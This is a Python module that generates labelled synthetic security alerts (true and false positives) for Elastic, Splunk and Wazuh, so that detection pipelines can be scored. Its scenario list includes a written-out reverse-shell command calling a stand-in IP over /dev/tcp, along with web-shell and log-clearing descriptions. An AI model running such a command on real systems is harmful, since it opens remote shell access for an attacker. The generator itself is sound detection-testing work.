"""Deterministic synthetic security event generation and durable event storage.

A "genuine" event is a true positive (real malicious activity); a "false positive"
event is benign activity that resembles a detection signature. Every generated
record keeps its ground-truth verdict in the envelope so detection pipelines can
be scored against it.
"""
from __future__ import annotations

import fcntl
import hashlib
import json
import os
import random
import threading
from dataclasses import dataclass
from datetime import datetime, timedelta, timezone
from pathlib import Path
from typing import Any

from . import formats

TRUE_POSITIVE = "true_positive"
FALSE_POSITIVE = "false_positive"

CONNECTORS = {
    "elastic": {
        "name": "sec-events-elastic",
        "title": "Elastic Security (ECS 8.11) event generator",
        "port": 8801,
        "sse_port": 8901,
        "format": "Elastic Common Schema 8.11 / Elastic Security alert",
        "index": ".alerts-security.alerts",
    },
    "splunk": {
        "name": "sec-events-splunk",
        "title": "Splunk Enterprise Security (CIM / HEC) event generator",
        "port": 8802,
        "sse_port": 8902,
        "format": "Splunk Common Information Model over HTTP Event Collector",
        "index": "notable",
    },
    "wazuh": {
        "name": "sec-events-wazuh",
        "title": "Wazuh (alert JSON) event generator",
        "port": 8803,
        "sse_port": 8903,
        "format": "Wazuh alert JSON (alerts.json)",
        "index": "wazuh-alerts-*",
    },
}


@dataclass(frozen=True)
class Scenario:
    name: str
    verdict: str
    category: str
    action: str
    technique: str | None
    description: str
    benign_reason: str | None = None


TP_SCENARIOS = [
    Scenario("brute_force_success", TRUE_POSITIVE, "authentication", "logon-failure-then-success", "T1110",
             "300 failed SSH logins followed by a successful root login from a new external IP"),
    Scenario("reverse_shell", TRUE_POSITIVE, "process", "process-started", "T1059",
             "bash -i >& /dev/tcp/203.0.113.77/4444 0>&1 spawned by the web server user"),
    Scenario("privilege_escalation", TRUE_POSITIVE, "process", "sudo-to-root", "T1548",
             "Non-admin user ran sudo su - and obtained a root shell"),
    Scenario("data_exfiltration", TRUE_POSITIVE, "network", "large-outbound-transfer", "T1041",
             "4.2 GB uploaded from a database host to an unknown external endpoint"),
    Scenario("web_shell", TRUE_POSITIVE, "web", "http-post", "T1505.003",
             "cmd.jsp invoked with cmd=id in the upload directory, returning HTTP 200"),
    Scenario("credential_stuffing", TRUE_POSITIVE, "authentication", "credential-stuffing", "T1110.004",
             "12k logins against the SSO portal from a single proxy network"),
    Scenario("lateral_movement", TRUE_POSITIVE, "network", "smb-psexec", "T1021.002",
             "PsExec service created on 14 hosts within 90 seconds"),
    Scenario("defense_evasion", TRUE_POSITIVE, "process", "log-clearing", "T1070",
             "auditd stopped and /var/log/auth.log truncated after an intrusion"),
    Scenario("crypto_mining", TRUE_POSITIVE, "network", "stratum-connection", "T1496",
             "Outbound stratum+tcp mining pool connection from a production worker"),
    Scenario("malware_download", TRUE_POSITIVE, "network", "executable-download", "T1105",
             "Unsigned PE binary fetched from a newly registered domain"),
]

FP_SCENARIOS = [
    Scenario("helpdesk_password_reset", FALSE_POSITIVE, "authentication", "logon-failure-then-success", "T1110",
             "Repeated failed logins then success during a helpdesk password reset",
             "Ticket HD-4471 confirms the account owner was on the phone with support"),
    Scenario("approved_vuln_scanner", FALSE_POSITIVE, "network", "port-scan", "T1046",
             "Port sweep across the server VLAN from an internal host",
             "Source is the registered Qualys scanner in the approved change window"),
    Scenario("scheduled_backup", FALSE_POSITIVE, "network", "large-outbound-transfer", "T1041",
             "3.8 GB nightly transfer to an external-looking endpoint",
             "Destination is the corporate offsite backup vault, per backup schedule"),
    Scenario("ci_runner_sudo", FALSE_POSITIVE, "process", "sudo-to-root", "T1548",
             "Build account invoked sudo su - on a CI runner",
             "Jenkins job builds containers and runs privileged steps by design"),
    Scenario("authorized_pentest", FALSE_POSITIVE, "process", "process-started", "T1059",
             "Shell spawned with /dev/tcp arguments from a workstation",
             "Approved red-team exercise PT-2026-04, source in the allowlist"),
    Scenario("package_update", FALSE_POSITIVE, "network", "executable-download", "T1105",
             "Binary download followed by execution on 40 hosts",
             "Signed package from the internal OS mirror during patch Tuesday"),
    Scenario("healthcheck_auth_failures", FALSE_POSITIVE, "authentication", "logon-failure", "T1110",
             "Burst of failed logins for a service account",
             "Load balancer health probe uses a rotated credential, no interactive session"),
    Scenario("dev_test_fixture", FALSE_POSITIVE, "web", "http-post", "T1505.003",
             "POST containing cmd=id to a test endpoint",
             "Integration-test fixture in the staging repo, no filesystem writes"),
    Scenario("browser_doh_traffic", FALSE_POSITIVE, "network", "high-entropy-dns", "T1071",
             "High-entropy DNS queries to an external resolver",
             "Browser DNS-over-HTTPS feature enabled by endpoint policy"),
    Scenario("clock_skew_travel", FALSE_POSITIVE, "authentication", "impossible-travel", "T1078",
             "Same user authenticated from two countries within minutes",
             "Laptop clock skewed by 9 hours; VPN exit is the usual corporate gateway"),
]

SCENARIOS = {TRUE_POSITIVE: TP_SCENARIOS, FALSE_POSITIVE: FP_SCENARIOS}

DATA_ROOT = Path(os.environ.get("SEC_EVENT_DATA_DIR", Path(__file__).resolve().parent.parent / "data"))


def connector_dir(connector: str) -> Path:
    path = DATA_ROOT / connector
    path.mkdir(parents=True, exist_ok=True)
    return path


def store_path(connector: str) -> Path:
    return connector_dir(connector) / "events.jsonl"


def _timestamp(base: datetime, index: int, rng: random.Random) -> str:
    moment = base - timedelta(seconds=(3600 - index * 31) + rng.randint(0, 20))
    return moment.isoformat(timespec="milliseconds").replace("+00:00", "Z")


def _uid(connector: str, seq: int, seed: int) -> str:
    digest = hashlib.sha1(f"{connector}:{seed}:{seq}".encode()).hexdigest()
    return f"{connector[:3]}-{seed}-{seq:04d}-{digest[:12]}"


def build_event(connector: str, seq: int, seed: int, verdict: str,
                scenario: Scenario | None = None, base: datetime | None = None) -> dict[str, Any]:
    """Build one envelope (ground truth + platform-native document)."""
    rng = random.Random(f"{connector}:{seed}:{seq}")
    scenario = scenario or rng.choice(SCENARIOS[verdict])
    base = base or datetime.now(timezone.utc)
    ts = _timestamp(base, seq, rng)
    uid = _uid(connector, seq, seed)
    document = formats.format_event(connector, scenario, rng, ts, uid, verdict)
    return {
        "id": 0,  # assigned by EventStore.append()
        "connector": connector,
        "uid": uid,
        "verdict": verdict,
        "ground_truth": verdict,
        "scenario": scenario.name,
        "generated_at": ts,
        "event": document,
    }


class EventStore:
    """JSONL-backed queue shared by every transport of a connector."""

    def __init__(self, connector: str):
        self.connector = connector
        self.path = store_path(connector)
        self._lock = threading.Lock()

    def clear(self) -> None:
        with self._lock:
            self.path.write_text("", encoding="utf-8")

    def append(self, events: list[dict[str, Any]]) -> list[dict[str, Any]]:
        with self._lock:
            with open(self.path, "a+", encoding="utf-8") as handle:
                fcntl.flock(handle.fileno(), fcntl.LOCK_EX)
                handle.seek(0)
                next_id = 1 + max((int(json.loads(line)["id"]) for line in handle if line.strip()), default=0)
                stored = []
                for event in events:
                    event = dict(event)
                    event["id"] = next_id
                    next_id += 1
                    handle.write(json.dumps(event, sort_keys=True) + "\n")
                    stored.append(event)
                handle.flush()
                fcntl.flock(handle.fileno(), fcntl.LOCK_UN)
        return stored

    def load(self) -> list[dict[str, Any]]:
        with self._lock:
            with open(self.path, "a+", encoding="utf-8") as handle:
                fcntl.flock(handle.fileno(), fcntl.LOCK_SH)
                handle.seek(0)
                events = [json.loads(line) for line in handle if line.strip()]
                fcntl.flock(handle.fileno(), fcntl.LOCK_UN)
        return events

    def poll(self, since_id: int = 0, limit: int = 50,
             verdict: str | None = None) -> dict[str, Any]:
        matches = [e for e in self.load()
                   if e["id"] > since_id and (verdict is None or e["verdict"] == verdict)]
        page = matches[: max(0, limit)]
        return {
            "connector": self.connector,
            "events": page,
            "count": len(page),
            "next_since_id": page[-1]["id"] if page else since_id,
            "remaining": len(matches) - len(page),
        }

    def stats(self) -> dict[str, Any]:
        events = self.load()
        by_verdict: dict[str, int] = {}
        by_scenario: dict[str, int] = {}
        for event in events:
            by_verdict[event["verdict"]] = by_verdict.get(event["verdict"], 0) + 1
            name = event["scenario"]
            by_scenario[name] = by_scenario.get(name, 0) + 1
        return {
            "connector": self.connector,
            "total": len(events),
            "by_verdict": by_verdict,
            "by_scenario": by_scenario,
            "last_id": events[-1]["id"] if events else 0,
        }


def generate_batch(connector: str, count: int, false_positive_count: int = 0,
                   seed: int = 20261211) -> dict[str, Any]:
    """Generate and persist an exact verdict split for one connector."""
    if count < 0 or not 0 <= false_positive_count <= count:
        raise ValueError("require 0 <= false_positive_count <= count")
    rng = random.Random(f"batch:{connector}:{seed}:{count}:{false_positive_count}")
    verdicts = [FALSE_POSITIVE] * false_positive_count + [TRUE_POSITIVE] * (count - false_positive_count)
    rng.shuffle(verdicts)
    base = datetime.now(timezone.utc)
    store = EventStore(connector)
    offset = store.stats()["last_id"]
    events = [build_event(connector, offset + i + 1, seed, verdict, base=base)
              for i, verdict in enumerate(verdicts)]
    stored = store.append(events)
    return {
        "connector": connector,
        "generated": len(stored),
        "false_positive": false_positive_count,
        "true_positive": count - false_positive_count,
        "first_id": stored[0]["id"] if stored else None,
        "last_id": stored[-1]["id"] if stored else None,
        "stats": store.stats(),
    }
